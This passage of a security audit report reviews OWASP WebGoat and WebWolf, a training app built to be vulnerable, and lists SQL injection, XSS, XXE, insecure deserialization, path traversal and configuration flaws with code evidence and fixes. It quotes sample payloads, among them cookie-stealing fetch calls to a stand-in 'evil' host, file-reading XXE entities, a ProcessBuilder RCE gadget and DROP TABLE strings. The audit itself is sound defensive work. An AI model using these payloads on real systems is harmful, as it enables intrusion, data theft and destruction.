- **Explanation**: The `action` value passed to `log()` is the raw SQL query string containing the unsanitized user input. The only transformation is replacing single quotes with double quotes (`action.replace('\'', '"')`), which does not neutralize the injection: the attacker can inject using a double-quote-terminated payload or comment out the remainder of the INSERT (e.g. `name = x'); DROP TABLE access_log; --` style payloads, or `x' , (SELECT ...)) --` after quote replacement). This gives a second injection point into `access_log`, allowing data modification/deletion and, in some DBs, stacked-query execution. The `SQLException` is only printed to stderr, so failures are silent.

### [MEDIUM] Reflected/Stored XSS through unescaped database values and error messages in HTML output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:118`
- **CWE**: CWE-79
- **Evidence**:
```java
            table.append("<td>" + results.getString(i) + "</td>");
```
```java
            return failed(this)
                .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
                .build();
```
- **Explanation**: The generated table is built as raw HTML and returned as the assignment output, which the WebGoat UI renders as markup. Values returned from the database are inserted without HTML escaping, so any attacker-controlled content stored in the `employees` table (or injected via the SQL injection above, e.g. `UNION SELECT '<script>...</script>'`) is rendered as HTML/JavaScript in the victim's browser. Likewise, raw JDBC exception messages (which commonly echo the malformed query containing the attacker's payload) are concatenated into the HTML response, enabling reflected XSS. Result: script execution in the context of the application origin, allowing session/cookie theft and CSRF-style actions on behalf of the user.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [CRITICAL] SQL Injection via string concatenation of user-controlled parameters
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50`
- **CWE**: CWE-89
- **Evidence**:
```java
      String queryInjection =
          "SELECT * FROM employees WHERE last_name = '"
              + name
              + "' AND auth_tan = '"
              + auth_tan
              + "'";
      try (Connection connection = dataSource.getConnection()) {
        ...
        Statement statement = connection.createStatement(TYPE_SCROLL_SENSITIVE, CONCUR_UPDATABLE);
        SqlInjectionLesson8.log(connection, queryInjection);
        statement.execute(queryInjection);
```
- **Explanation**: The `name` and `auth_tan` request parameters (bound directly from the HTTP request at line 44) are concatenated verbatim into a SQL statement that is then executed with `Statement.execute()`. No `PreparedStatement`/parameter binding and no validation are used. An attacker can break out of the quoted literal (e.g. `name = x' OR '1'='1`) to alter the query semantics, and because HSQLDB permits multiple statements separated by `;` in a single `execute()` call, stacked queries are possible as well — allowing arbitrary read/write of the `employees` table (salary tampering, `auth_tan` bypass) or, depending on the HSQLDB configuration/permissions, other schema objects. The lesson logic itself confirms the impact: the check at lines 69-70 succeeds only when the injected statement has modified John Doe's salary, i.e. the injection is directly exploitable to mutate database rows. The transaction is committed on success (line 72), so the tampered data is persisted.

### [MEDIUM] Reflected XSS through unescaped SQL exception message
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:87`
- **CWE**: CWE-79
- **Evidence**:
```java
      } catch (SQLException e) {
        return failed(this)
            .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
            .build();
      }
```
- **Explanation**: When the injected query causes a syntax error, the JDBC driver exception message typically embeds the offending SQL text, which contains the attacker-supplied `name`/`auth_tan` values. That message is concatenated into an HTML fragment and returned as the assignment `output`, which is rendered as HTML by the client without escaping. An attacker can therefore submit a payload such as `name = <script>fetch('//evil/'+document.cookie)</script>` and have it reflected verbatim into the page, enabling script execution in the victim's session (session/cookie theft, CSRF-token exfiltration, UI redressing). The message should be HTML-escaped or the raw driver message should not be returned to the client.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [CRITICAL] Insecure Deserialization via XStream (arbitrary type instantiation / RCE)
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:26-42`
- **CWE**: CWE-502
- **Evidence**:
```java
XStream xstream = new XStream();
xstream.setClassLoader(Contact.class.getClassLoader());
xstream.alias("contact", ContactImpl.class);
xstream.ignoreUnknownElements();
Contact contact = null;
...
contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The endpoint takes fully attacker-controlled XML from the `payload` request parameter and deserializes it with an XStream instance that has **no type allow-list** (`XStream.setupDefaultSecurity` / `xstream.allowTypes(...)` is never called) and no `denyTypes`/security framework configuration. XStream will therefore instantiate *any* class present on the classpath, not just `ContactImpl`, and the cast to `Contact` is only a compile-time/erasure check — the object is already constructed and its field initializers / setters / `readResolve` have already run by the time the `ClassCastException` is thrown.

The "sanitization" of the payload is ineffective and in fact aids exploitation: it only strips `+`, `\r`, `\n` and normalizes `> ` / ` <`, which is trivially bypassed (e.g. `<string>` tags, nested elements, CDATA, or simply avoiding the stripped sequences). It does not restrict element names, so an attacker can submit a payload such as:

```xml
<java.lang.ProcessBuilder>
  <command><string>calc</string></command>
  <command><string>/c</string></command>
  <command><string>id</string></command>
</java.lang.ProcessBuilder>
```

or any other gadget chain available on the classpath (e.g. `javax.script.ScriptEngineManager`, `com.sun.rowset.JdbcRowSetImpl` for JNDI-based RCE, `java.lang.Runtime`/`Method` invocation chains depending on the XStream version and JDK). Because `ignoreUnknownElements()` is enabled, unknown elements are silently ignored, further widening the attack surface.

Impact: remote code execution on the server with the privileges of the application process, plus SSRF/LFI via JNDI or file-reading gadgets. The `catch (Exception ex)` block even leaks the exception message back to the client, giving the attacker a feedback oracle for blind exploitation.

Fix: configure XStream with an explicit allow-list (e.g. `xstream.addPermission(NoTypePermission.NONE)` plus `xstream.allowTypes(new Class[]{ContactImpl.class})` / `allowTypesByWildcard`) and upgrade to a patched XStream version, or migrate to a data-binding format (Jackson with `enableDefaultTyping` disabled) instead of XML deserialization.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [MEDIUM] Reflected XSS — unescaped user input concatenated into HTML response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```java
  cart.append("<p>We have charged credit card:" + field1 + "<br />");
```
and the value is returned to the caller as the raw response body:
```java
        return success(this)
            .feedback("xss-reflected-5a-success-console")
            .output(cart.toString())
            .build();
```
- **Explanation**: `field1` is taken directly from the request parameter (`@RequestParam String field1`) and concatenated into an HTML fragment that is written back to the response without any output encoding/escaping. An attacker can inject arbitrary markup, e.g. `field1=<script>alert(document.cookie)</script>` or `field1="><img src=x onerror=fetch('//evil/'+document.cookie)>`, and the payload is reflected verbatim into the page, executing in the victim's browser context and enabling session/cookie theft, CSRF-token exfiltration, or arbitrary actions as the victim. The only guard is the `XSS_PATTERN` regex, which merely decides whether the assignment is graded as solved/failed — it does not sanitize the value, and the value is echoed in the failure branch as well (`failed(this).feedback(...).output(cart.toString())`), so the payload is reflected regardless of whether the pattern matches. Note that this is the deliberately vulnerable endpoint of the WebGoat XSS training lesson, but as written the endpoint is genuinely exploitable reflected XSS and must never be deployed outside a controlled training environment.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [HIGH] XML External Entity (XXE) injection via user-supplied comment payload
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```java
    try {
      Comment comment = comments.parseXml(commentStr, false);
      if (fileContentsForUser.contains(comment.getText())) {
        comment.setText("Nice try, you need to send the file to WebWolf");
      }
      comments.addComment(comment, user, false);
    } catch (Exception e) {
      return failed(this).output(e.toString()).build();
    }
```
- **Explanation**: The endpoint accepts an arbitrary attacker-controlled body (`@RequestBody String commentStr`, `consumes = ALL_VALUE`) and hands it straight to an XML parser (`comments.parseXml(...)`). The parser is invoked in the "untrusted" mode (`false`), i.e. DTD/external-entity processing is enabled so that the lesson's blind XXE can be exercised. An attacker submits a payload such as:

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///home/webgoat/.webgoat/XXE/<user>/secret.txt"> ]>
<comment><text>&xxe;</text></comment>
```

The parser resolves the external entity, reading the server-side secret file. Because the resolved entity text is compared against the per-user secret (`fileContentsForUser.contains(comment.getText())`), the response becomes a blind oracle: the attacker learns whether the guessed content matches, and by using parameter entities with an out-of-band channel (WebWolf) the full file content can be exfiltrated. Additionally, the error path returns `e.toString()` to the client, leaking parser internals (file paths, entity resolution errors) that help an attacker refine the attack. The fix is to disable DTDs and external entities on the parser (`disallow-doctype-decl`, `external-general-entities=false`, `external-parameter-entities=false`, `XMLConstants.FEATURE_SECURE_PROCESSING`) and not return raw exception text.

### [MEDIUM] Path traversal in secret-file creation through unsanitized username
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:56`
- **CWE**: CWE-22
- **Evidence**:
```java
    File targetDirectory = new File(webGoatHomeDirectory, "/XXE/" + user.getUsername());
    if (!targetDirectory.exists()) {
      targetDirectory.mkdirs();
    }
    try {
      Files.writeString(new File(targetDirectory, "secret.txt").toPath(), fileContents, UTF_8);
    } catch (IOException e) {
      log.error("Unable to write 'secret.txt' to '{}'", targetDirectory);
    }
```
- **Explanation**: The user-supplied `username` is concatenated directly into a filesystem path with no normalization or validation of path separators / `..` sequences. A user registering (or renaming themselves to) a name such as `../../../../tmp/pwn` makes `targetDirectory` resolve outside `webgoatHomeDirectory`, and `mkdirs()` plus `Files.writeString()` then create directories and write a `secret.txt` file at an attacker-chosen location on the server filesystem (arbitrary file write / directory creation outside the intended sandbox, CWE-73). The path should be canonicalized and the username validated (e.g. restricted to `[A-Za-z0-9_-]+`) before being used to build the path.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) injection via unhardened XMLInputFactory
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:71`
- **CWE**: CWE-611
- **Evidence**:
```java
    var jc = JAXBContext.newInstance(Comment.class);
    var xif = XMLInputFactory.newInstance();

    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));

    var unmarshaller = jc.createUnmarshaller();
    return (Comment) unmarshaller.unmarshal(xsr);
```
- **Explanation**: `XMLInputFactory.newInstance()` is created with its default settings, which enable DTD support and external entity resolution (`XMLInputFactory.SUPPORT_DTD` and `IS_SUPPORTING_EXTERNAL_ENTITIES` both default to `true`). The only hardening is applied conditionally on the `securityEnabled` flag, so whenever that flag is `false` (the default path exercised by the lesson and by any caller that does not explicitly opt in), attacker-supplied XML posted as a comment is parsed with full DTD/external-entity capability. A malicious payload such as:

```xml
<?xml version="1.0"?>
<!DOCTYPE c [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<comment><author>a</author><dateTime>2024-01-01, 00:00:00</dateTime><text>&xxe;</text></comment>
```

is resolved by the StAX reader and the file contents are echoed back into the unmarshalled `Comment`, giving arbitrary local file disclosure (and, if the parser is allowed to reach out, SSRF to internal hosts or data exfiltration through out-of-band DTD/entity references). The `TODO fix me disabled for now.` comment confirms the protection is intentionally not enforced. Even in the "secure" branch, only `ACCESS_EXTERNAL_DTD`/`ACCESS_EXTERNAL_SCHEMA` are restricted; `SUPPORT_DTD` and `IS_SUPPORTING_EXTERNAL_ENTITIES` are never disabled, so the parser still processes DTDs and can still be abused for entity-expansion DoS (see next finding).

### [MEDIUM] XML entity expansion (billion laughs) denial of service
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:74`
- **CWE**: CWE-776
- **Evidence**:
```java
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }
```
- **Explanation**: The "hardened" branch only restricts *external* DTD/schema access. It never sets `XMLInputFactory.SUPPORT_DTD` to `false` nor `XMLInputFactory.IS_SUPPORTING_EXTERNAL_ENTITIES` to `false`, so internal DTD subsets are still parsed and internal entities are still expanded. An attacker can submit a comment containing a recursive entity definition ("billion laughs"):

```xml
<!DOCTYPE lolz [ <!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;"> ]>
```

which causes exponential entity expansion inside the JVM, consuming CPU and memory and degrading or halting the application (and, depending on the JDK limits, surfacing as an `OutOfMemoryError`/DoS). The correct fix is to disable DTD support and external entities outright on the factory before creating the stream reader.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) injection via user-supplied XML body
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:58`
- **CWE**: CWE-611
- **Evidence**:
```java
if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
    try {
        Comment comment = comments.parseXml(commentStr, false);
        comments.addComment(comment, user, false);
        if (checkSolution(comment)) {
            attackResult = success(this).build();
        }
    } catch (Exception e) {
```
- **Explanation**: The endpoint accepts an arbitrary attacker-controlled request body and, whenever the `Content-Type` header contains `application/xml`, hands it straight to an XML parser (`comments.parseXml(commentStr, false)`) with no hardening performed at this layer — no DTD/external-entity disabling, no `FEATURE_SECURE_PROCESSING`, no `disallow-doctype-decl`, no blocking of `file:`/`http:` external resolvers. The lesson's own success check (`checkSolution`) even rewards the attacker for getting file-system directory names into the parsed text, which confirms the parser resolves external entities. An attacker simply POSTs to `/xxe/content-type` with `Content-Type: application/xml` and a payload such as:

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<comment><text>&xxe;</text></comment>
```

If the underlying parser (in `CommentsCache.parseXml`) leaves external entities enabled, the entity is resolved server-side and the contents of local files (or the result of an attacker-controlled outbound HTTP request, enabling SSRF) are reflected back in the parsed comment / error output. The controller is the untrusted-input entry point for this XXE sink and performs none of the mitigations that would make the parse safe.

### [LOW] Internal stack trace disclosed to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
    String error = ExceptionUtils.getStackTrace(e);
    attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
}
```
- **Explanation**: Any exception raised while handling the request (including XML parser errors that reveal internal class names, library versions, and file-system paths) is converted to a full stack trace and returned verbatim in the HTTP response body via `AttackResult.output(...)`. This gives an unauthenticated-to-the-assignment attacker detailed internal implementation information (package names, dependency versions, absolute paths) that is useful for fingerprinting the stack and chaining further attacks such as identifying the vulnerable XML library and its known CVEs. Only a generic error message should be returned to the client.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) injection via untrusted comment body
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```java
  @PostMapping(path = "/xxe/simple", consumes = ALL_VALUE, produces = APPLICATION_JSON_VALUE)
  @ResponseBody
  public AttackResult createNewComment(
      @RequestBody String commentStr, @CurrentUser WebGoatUser user) {
    String error = "";
    try {
      var comment = comments.parseXml(commentStr, false);
      comments.addComment(comment, user, false);
```
```java
  @RequestMapping(
      path = "/xxe/sampledtd",
      consumes = ALL_VALUE,
      produces = MediaType.TEXT_PLAIN_VALUE)
  @ResponseBody
  public String getSampleDTDFile() {
    return """
<?xml version="1.0" encoding="UTF-8"?>
<!ENTITY % file SYSTEM "file:replace-this-by-webgoat-temp-directory/XXE/secret.txt">
<!ENTITY % all "<!ENTITY send SYSTEM 'http://replace-this-by-webwolf-base-url/landing?text=%file;'>">
%all;
""";
  }
```
- **Explanation**: The controller accepts an arbitrary raw request body (`consumes = ALL_VALUE`, `@RequestBody String`) and hands it straight to the XML parser with the "secure" flag set to `false`, i.e. DTD/external-entity processing is enabled. No input validation, no entity-expansion hardening, and no allow-list is applied before parsing. The lesson even ships a ready-made payload template (`/xxe/sampledtd`) containing a `SYSTEM` entity referencing a local file and an out-of-band HTTP callback. An attacker (any authenticated user, or an unauthenticated client if the endpoint is reachable pre-login) can POST a document such as:

```xml
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<comment><text>&xxe;</text></comment>
```

The parser resolves the external entity and the resolved file content is stored in the comment text and echoed back in the response/`checkSolution()` result, giving arbitrary local file disclosure; swapping the entity URI for `http://internal-host/...` yields server-side request forgery (and blind OOB exfiltration via the `send` entity). Impact: disclosure of secrets/credentials from the server filesystem and SSRF into internal network services.

### [LOW] Full stack trace returned to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60`
- **CWE**: CWE-209
- **Evidence**:
```java
      } catch (Exception e) {
        error = ExceptionUtils.getStackTrace(e);
      }
      return failed(this).output(error).build();
```
- **Explanation**: Any exception raised while parsing the attacker-supplied XML (malformed XML, entity resolution errors, etc.) is caught and its complete stack trace — including internal class/package names, library versions, file paths and line numbers — is serialized into the JSON response body. This gives an attacker a detailed map of the application's internals and dependency versions, which materially assists further attacks (e.g. crafting payloads against the specific XML parser in use, CVE targeting, or chaining with the XXE above). The trace should be logged server-side and only a generic error message returned to the client.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path Traversal / Arbitrary File Write via Untrusted Upload Filename
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```java
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: `multipartFile.getOriginalFilename()` is fully attacker-controlled (it is the `filename` attribute of the client-supplied `Content-Disposition` header, never validated by the servlet container). It is passed straight into `Path.resolve()` without any sanitization or containment check against `destinationDir`. An authenticated user can therefore:
  - Use relative traversal segments, e.g. `filename="../../../../tmp/pwned.jsp"` or `../../../webapps/ROOT/shell.jsp`, to escape the per-user upload directory and write the uploaded content anywhere the application process has write permission.
  - Use an absolute path, e.g. `filename="/etc/cron.d/evil"` or `filename="/opt/app/application.properties"`, in which case `Path.resolve()` discards the base path entirely and returns the absolute path, again allowing overwrite of arbitrary files.
  - Because `Files.deleteIfExists(destinationFile)` is executed first, existing files at the target location are deleted and replaced — enabling destructive overwrite of configuration files, templates, or static resources (leading to remote code execution if a JSP/TXT template is overwritten, or denial of service by deleting files).
  The fix is to take only `Paths.get(filename).getFileName()` (strip any directory components), reject names containing `..` or path separators, and verify that `destinationFile.normalize().startsWith(destinationDir.toPath().normalize())` before copying.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] Plaintext password storage/verification via NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:84-87`
- **CWE**: CWE-256 (Plaintext Storage of a Password) / CWE-916 (Use of Password Hash With Insufficient Computational Effort)
- **Evidence**:
```java
  @Bean
  public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
  }
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing at all — passwords are compared and stored in clear text. This bean is picked up by Spring Security's `DaoAuthenticationProvider`, so every WebWolf user password is kept verbatim in the user store (database) and compared with plain string equality. Any database dump, backup, SQL injection elsewhere, or log leak immediately discloses all user credentials, which are commonly reused across systems. It also removes any protection against offline brute force. A `BCryptPasswordEncoder`/`DelegatingPasswordEncoder` should be used instead.

### [MEDIUM] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```java
          .csrf(csrf -> csrf.disable())
```
- **Explanation**: Disabling CSRF tokens for the whole application means any authenticated user's browser can be made to issue state-changing requests to WebWolf (e.g. creating HTTP requests, uploading files, changing user settings, deleting/renaming stored files) by visiting an attacker-controlled page. Because the session cookie is sent automatically by the browser, the forged requests are executed with the victim's privileges. Since WebWolf is an intentionally vulnerable teaching application, this weakens the demonstration of other protections and is a genuine CSRF weakness in the shipped configuration.

### [MEDIUM] Unauthenticated access to file upload and outbound request endpoints
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:44`
- **CWE**: CWE-284 (Improper Access Control) / CWE-918 (Server-Side Request Forgery)
- **Evidence**:
```java
                auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: `POST /requests` is the WebWolf endpoint used to register an outbound HTTP request (URL, method, body) that the server later fetches, and `POST /files` stores an uploaded file. Marking both as `permitAll()` allows an unauthenticated attacker to: (a) trigger arbitrary server-side HTTP requests to internal hosts/ports (SSRF, e.g. reaching cloud metadata endpoints or internal admin services), and (b) upload arbitrary content to the server without any credential. The only remaining check is the application-level check inside the controller, so any bypass there is directly reachable by anonymous users. These endpoints should require authentication (or at least be restricted to authenticated roles).

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [MEDIUM] Detailed stack traces returned to clients on every error
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: `include-stacktrace=always` makes the Spring Boot error controller serialize the full exception (including stack frames, class/package names, file paths and often the offending SQL or request parameter values) into the HTTP error response body. Any unauthenticated or low-privilege user who triggers a 4xx/5xx (e.g. malformed input, missing parameter, failed validation) receives internal implementation details. This materially assists attackers in fingerprinting the framework version, discovering internal class names for further gadget/endpoint discovery, and leaking sensitive values that appear in exception messages (SQL statements, file paths, session data). It should be `never` (or `on-param` at most) outside of local development.

### [MEDIUM] Spring Boot Actuator `env` and `configprops` endpoints exposed over HTTP
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200
- **Evidence**:
```
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: Exposing the `env` and `configprops` actuator endpoints publishes the entire resolved `Environment` and the bound `@ConfigurationProperties` objects to any client that can reach the management port/path. Even with Spring's default value sanitization, these endpoints leak the full set of configuration keys (revealing internal infrastructure such as `webgoat.server.directory`, `webwolf.*` endpoints, datasource locations, OAuth client ids) and, for properties whose names do not match the sanitizer patterns (e.g. `webgoat.database.connection.string`, `webgoat.url`, `webgoat.mail.url`, `spring.security.oauth2.client.registration.github.client-id`), the literal values are returned verbatim. This is useful reconnaissance and can disclose credentials that are stored under non-standard property names. These endpoints should not be exposed in a deployed profile, or must be restricted to authenticated/authorized roles and a separate management port bound to loopback.

### [LOW] Health endpoint discloses internal component details
- **File**: `src/main/resources/application-webgoat.properties:81`
- **CWE**: CWE-200
- **Evidence**:
```
management.endpoint.health.show-details=always
```
- **Explanation**: `show-details=always` returns per-component health details (database connection info, disk paths, mail/SSO sub-system status) to anonymous callers. Combined with the exposed `health` endpoint this gives an unauthenticated attacker a live view of the internal topology and confirms which dependencies are reachable, aiding targeted attacks. Use `when-authorized` with an authorized role instead.

### [LOW] Hardcoded default password for the TLS keystore
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The keystore password falls back to the literal `password` when the `WEBGOAT_KEYSTORE_PASSWORD` environment variable is not set. A deployment that enables SSL (`WEBGOAT_SSLENABLED=true`) without supplying the variable uses a publicly known, trivially guessable password protecting the private key; anyone with the shipped `goatkeystore.pkcs12` (or a copy of the artifact) can extract the key material and impersonate the server. The default should be empty/fail-fast so the application refuses to start rather than silently using a weak secret.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [MEDIUM] Hardcoded credentials embedded in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The account password for the `Jerry` user is hardcoded in a file that is served as a static asset to every visitor of the application. Anyone can view the page source (or download the JS bundle) and recover the plaintext credential, then authenticate as that user against `JWT/refresh/login` to obtain a valid access/refresh token pair. Because the credential is shipped to the client, it cannot be treated as a secret and provides no protection for the account; if the same credential is reused elsewhere or on a production-like deployment, it results in full account compromise. Credentials must never be embedded in client-delivered code — the login form should collect them at runtime.

### [LOW] Sensitive authentication tokens stored in localStorage
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13-14`
- **CWE**: CWE-922
- **Evidence**:
```
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: The access token and the long-lived refresh token are persisted in `localStorage`, which is readable and writable by any JavaScript running in the page's origin. A single reflected or stored XSS flaw anywhere in the application (including in the lesson content itself, which is attacker-influenced) allows an attacker to exfiltrate both tokens via `localStorage.getItem(...)` and replay them against the API from an external host until they expire, resulting in complete account takeover. Tokens should be kept in `HttpOnly`, `Secure`, `SameSite` cookies (or held in memory only) so that script injection cannot read them.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [MEDIUM] DOM-based XSS via unescaped server response injected with `.html()`
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:171-182`
- **CWE**: CWE-79
- **Evidence**:
```javascript
  renderFeedback: function (feedback) {
      var s = this.removeSlashesFromJSON(feedback);
      this.$curFeedback.html(polyglot.t(s) || "");
      this.$curFeedback.show(400)

  },

  renderOutput: function (output) {
      var s = this.removeSlashesFromJSON(output);
      this.$curOutput.html(polyglot.t(s) || "");
      this.$curOutput.show(400)
  },
```
- **Explanation**: The AJAX response body of the attack form (`data.feedback` / `data.output`) is written straight into the DOM with jQuery's `.html()`, which parses and executes HTML/script content. `polyglot.t()` is only a translation wrapper and performs no HTML escaping, and `removeSlashesFromJSON()` merely strips backslash escapes, so any markup in the response survives intact. Many WebGoat endpoints echo attacker-controlled input back in the `feedback`/`output` fields (e.g. XSS, SQLi, XXE and other injection lessons return the submitted payload or query results). An attacker who can influence the reflected value — by submitting a payload in the attack form, or by persisting a payload that is later returned by the server to another user — can inject `<img src=x onerror=...>` or `<script>` markup that executes in the victim's browser with their session, enabling session/token theft, CSRF-style privileged actions, or account takeover. The same pattern exists in `render()` (line 47, `this.$el.find('.lesson-content').html(this.model.get('content'))`) and `showTestParam()` (line 216), where the value is again injected as raw HTML instead of being set with `.text()` / properly escaped output. Fix: insert response text as plain text (`this.$curFeedback.text(...)`) or sanitize with a strict HTML allow-list before using `.html()`.
